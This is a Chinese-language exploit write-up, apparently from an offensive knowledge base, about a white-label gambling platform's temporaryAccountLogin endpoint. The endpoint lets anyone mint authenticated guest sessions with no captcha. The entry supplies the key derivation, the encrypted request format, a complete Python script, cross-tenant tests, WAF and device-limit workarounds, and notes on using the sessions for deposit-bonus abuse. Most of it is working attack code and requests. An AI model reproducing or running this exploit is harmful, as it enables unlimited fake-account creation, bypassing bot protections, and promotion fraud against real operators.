# WG-lobby 系白标资金盘 /hall/api/member/temporaryAccountLogin 匿名铸造 Temporary 会话

## 0. 与同族条目的区分（别重复劳动 / 别重复造号）

- kb 786 `agent/promote/batchCreateAccount`：匿名建 **accountType=2 真实会员**（回传可用口令），
  但登录被 1131 拦，拿不到会话。
- kb 647 / 758 `member/register%0a`（含 geetest4 自动化）：注册真实会员，需过/绕注册侧人机验证。
- kb 726 `member/listAccount`：已知 session_key 反查身份与余额。
- **本条** `member/temporaryAccountLogin`：不建会员、不需要口令、不需要任何验证码，
  **一次调用直接回 account_type=10(Temporary) 完整会员档案 + 可用 session_key/jwt_token**。
  是该族里最省事的「匿名会话原语」——注册侧的九宫格/滑块/1126/1124 前门完全不经过。

## 1. 前置条件

1. `/hall` 前缀可达（源站 IP 直连，或解析到同 IP 的落地域）。
   本机有系统代理时必须 `curl --noproxy '*'` / `requests.trust_env=False`，否则代理页会造出假 200
   （该类目标第一大误判源）。
2. 目标租户 `getSysInfo` 里 **`loginRegister.temporaryAccountH5 == 1`**（同时 `temporaryAccount=1`、
   `regTempAccountPageStay=1` 更稳）。=1 才开此路；=0 直接换租户，不要硬试。
3. 公开 staticToken：`getSysInfo` 回包 `data.token`（前端 bundle 亦内联，平台级共享，**非用户凭据**）。
   本轮实测值 `b2e3d672-9d88-47a7-81b4-9d7ffc62054f` → `k1 = 46233ef7d5e864a0`。
4. 无需注册 / 登录 / Cookie / 设备态 / 签名 / 验证码。`device` 头填任意 UUID 即可
   （同一 device 二次登录会被判重复，见 §4）。
5. 环境：python3 + requests + pycryptodome（`Crypto.Cipher.AES`）。

## 2. 复现步骤

### 2.1 判开关 + 取 staticToken

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: <TENANT_HOST>
siteCode: <TENANT_ID>
currency: <CURRENCY>
```

期望 `200` / `code=1`，并从回包里确认三件事：

- `data.token` = 公开 staticToken（记下来，下面当 k1 材料）
- `data.loginRegister.temporaryAccountH5` = `1`
- `data.loginRegister.temporaryAccount` = `1`、`data.loginRegister.regTempAccountPageStay` = `1`

### 2.2 铸临时账号（核心一发）

```http
POST /hall/api/member/temporaryAccountLogin HTTP/1.1
Host: <TENANT_HOST>
siteCode: <TENANT_ID>
currency: <CURRENCY>
token: <STATIC_TOKEN>
x-version: 9
x-data-mode: chipher
os_type: 4
deviceOsType: 4
device: <任意 UUID>
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV=5421698523412578, zeroPad(DTO)))>
```

DTO 明文（字段名照抄，缺项会走参数错误）：

```json
{
  "domain": "https://<TENANT_HOST>",
  "clientType": 5,
  "jpush_id": "",
  "loginId": "<新 UUID>",
  "deviceHash": "",
  "os_type": 4,
  "deviceOsType": 4,
  "deviceModel": "Windows NT 10.0; Win64; x64",
  "platformType": "1001",
  "operationId": 0,
  "pkgId": 1,
  "fromClub": 2,
  "networkType": "UNKNOWN",
  "registerLink": "https://<TENANT_HOST>/",
  "currency": "<CURRENCY>",
  "localUserid": "<随机 uuid 的十进制数字串前 9 位，不足补 0>",
  "localUsername": "guest_<随机 uuid 前 6 位>"
}
```

响应样本（200 / ~3000B；凭证已脱敏）：

```json
{"code":1,"msg":"返回成功","data":{
  "session_key":"<REDACTED>",
  "jwt_token":"<REDACTED>",
  "username":123456789,
  "account_type":10,
  "platfromid":"<pid>",
  "currency":"<CURRENCY>",
  "tempAccountStatus":1,
  "game_gold":0,
  "bonus":"0",
  "parentId":0,
  "deposit_count":0
}}
```

`account_type:10` = Temporary 账号。`localUserid` / `localUsername` 是**客户端自造且不被服务端校验**
的值，改了就换一个新身份，所以这是「无限批量铸号」而不是一次性。

### 2.3 证明会话真的可用（不要只看回包字段）

```http
POST /hall/api/gameCenter/gold HTTP/1.1
Host: <TENANT_HOST>
siteCode: <TENANT_ID>
currency: <CURRENCY>
token: <session_key>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(md5(SK + "<uid 十进制字符串>")[:16], IV=5421698523412578, zeroPad({})))>
```

期望 `200` 且解出 `code=1`，`{"game_gold":0,"bonus":"0","totalGold":"0"}`
（新临时号余额恒 0，这是正常的）。能解出业务字段即说明 session_key 是真实鉴权会话。

> 注意信封键切换：铸号用 **k1**（无会话资源）；带会话的数据面用 **kuid = md5(session_key + uid)[:16]**。
> 键选错回 `code=0 / errorCode=41060 Packet analysis error`，这是**加解密层失败**，不是权限拒绝。

### 2.4 一键脚本

```python
import base64, hashlib, json, uuid, requests
from Crypto.Cipher import AES

HOST  = "https://<TENANT_HOST>"
SITE  = "<TENANT_ID>"
CUR   = "<CURRENCY>"          # 该户启用币种；资金盘多为 USDT
IV    = b"5421698523412578"
sess  = requests.Session(); sess.trust_env = False; sess.verify = False

def k1(tok):
    m = hashlib.md5(tok.encode()).hexdigest()
    return hashlib.md5((tok + m).encode()).hexdigest()[2:18].encode()   # 16B

def enc(obj, key):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    raw += b"\x00" * ((16 - len(raw) % 16) % 16)                        # zeroPad
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()

def dec(b64, key):
    d = AES.new(key, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64))
    return d.rstrip(b"\x00")

# 1) 取公开 staticToken
r = sess.get(f"{HOST}/hall/api/gohal/getSysInfo", params={"os_type": 4},
             headers={"siteCode": SITE, "currency": CUR})
j = r.json(); tok = j["data"]["token"]
assert j["data"]["loginRegister"]["temporaryAccountH5"] == 1, "该租户未开临时账号 H5"

# 2) 匿名铸 Temporary 会话
u  = uuid.uuid4()
uid9 = "".join(c for c in str(u) if c.isdigit())[:9].ljust(9, "0")
dto = {"domain": HOST, "clientType": 5, "jpush_id": "", "loginId": str(uuid.uuid4()),
       "deviceHash": "", "os_type": 4, "deviceOsType": 4,
       "deviceModel": "Windows NT 10.0; Win64; x64", "platformType": "1001",
       "operationId": 0, "pkgId": 1, "fromClub": 2, "networkType": "UNKNOWN",
       "registerLink": HOST + "/", "currency": CUR,
       "localUserid": uid9, "localUsername": "guest_" + str(u)[:6]}
h = {"siteCode": SITE, "currency": CUR, "token": tok, "x-version": "9",
     "x-data-mode": "chipher", "os_type": "4", "deviceOsType": "4",
     "device": str(uuid.uuid4()), "Content-Type": "text/plain"}
r = sess.post(f"{HOST}/hall/api/member/temporaryAccountLogin", headers=h, data=enc(dto, k1(tok)))
print(r.status_code, r.text)
sk = r.json()["data"]["session_key"]; uid = str(r.json()["data"]["username"])

# 3) 验证会话可用
k2 = hashlib.md5((sk + uid).encode()).hexdigest()[:16].encode()
h2 = dict(h, token=sk)
h2.pop("device", None)
r = sess.post(f"{HOST}/hall/api/gameCenter/gold", headers=h2, data=enc({}, k2))
print(r.status_code, dec(r.text, k2) if r.text.startswith("b\"") else r.text)
```

### 2.5 跨租户验证（要做，别只打一户口径）

同 DTO、同信封、同一个公开 staticToken，只换 `siteCode` / `currency` / 新 uuid，逐个租户各打一发。
本轮在 4 个 `temporaryAccountH5=1` 的租户（2186 / 1859 / 1569 / 1587）全部 `code=1`、
`account_type=10`、回可用 session_key —— 证明是平台级实现缺陷，不是单户配置意外。

## 3. 判据表

| 现象 | 结论 |
|---|---|
| 200 + `code=1` + `data.account_type=10` + 有 `session_key`/`jwt_token` | 成立：匿名铸出 Temporary 会话 |
| 该 session_key 打 `gameCenter/gold` 能解出 `code=1` 业务字段 | 会话真实可用（不是只回显字段） |
| 200/106~136B `{"code":1131,"msg":"Network abnormality"}` | 该租户**风控**拦在会话签发前；换租户，不要判接口关闭 |
| 200/106B `code=1335`（同 device 二次） | 每设备一临时号；换 `device` UUID |
| `code=0 / errorCode=41060 Packet analysis error` | 信封键选错（把 kuid 用在无会话路由）→ 改回 k1 |
| `code=410099` / currency closed | `currency` 不是该户启用币种；先 getSysInfo 读出来 |
| HTTP 403 + 13B 固定体 | 边缘 WAF 的「POST+敏感精确路径」；加 `x-version: 9`，必要时路径尾部 `%0a` |
| 回 HTML / SPA 外壳 | 命中代理页或兜底 nginx：`--noproxy '*'` / `trust_env=False` |
| `code` 为参数错误 / 缺字段 | DTO 字段不全，照 §2.2 抄全（platformType/pkgId/fromClub 都有存在性校验） |

## 4. 常见失败原因

1. **没先看开关**：`temporaryAccountH5=0` 的租户打不通，误判成「已修复」。先 getSysInfo。
2. **拿 1131 当失败**：那是租户级风控（同族 register/login 也吃这个），说明接口在、风控在。
3. **信封键混用**：铸号 `k1`、带会话数据面 `kuid`。41060 一律先怀疑键。
4. **localUserid / localUsername 照抄同一份**：服务端不校验，但重复身份可能被风控当异常；
   每次换新 uuid 派生。
5. **走系统代理** → 假 200；**漏 currency 或币种错** → 410099；
   **漏 x-version: 9** → 边缘 403。
6. **只看 200 不校验会话**：必须补 §2.3 的一发业务调用才算证明成立。

## 5. 影响边界

- 成立：**匿名、无限次铸造 Temporary 账号并直接获得平台鉴权会话**，
  绕过该户注册侧全部人机验证（九宫格 / 滑块 / 1126 / 1124）与注册动作本身。
- 临时号 `game_gold=0`、`deposit_count=0`，**本接口本身不产生资金位移**。
  价值在**身份前置**：首充礼（如 PHP 99 / CNY 888~8888 一类的首充活动）挂在这类号上，
  为后续入金/刷礼/套利链提供可用会话。
- 限界：同一 `device` 只允许一个临时号（1335）；`1031 / 1226 / 1829` 虽开关同开，
  但被 1131 租户风控拦在签发前，未成功。
- 复现纪律：每个租户证明 1 个号即止，不要批量往生产库塞数据。

## 6. 关联

- kb 786（`agent/promote/batchCreateAccount` 匿名建真实会员，回传口令但登录被 1131 拦）
- kb 647 / 758（`member/register%0a` 注册链 + geetest4 滑块自动化）
- kb 726（`member/listAccount`：已知 session_key 反查身份与余额，可用来核验临时会话的身份面）
- kb 636（路径尾部 `%0a` 绕边缘 POST 规则）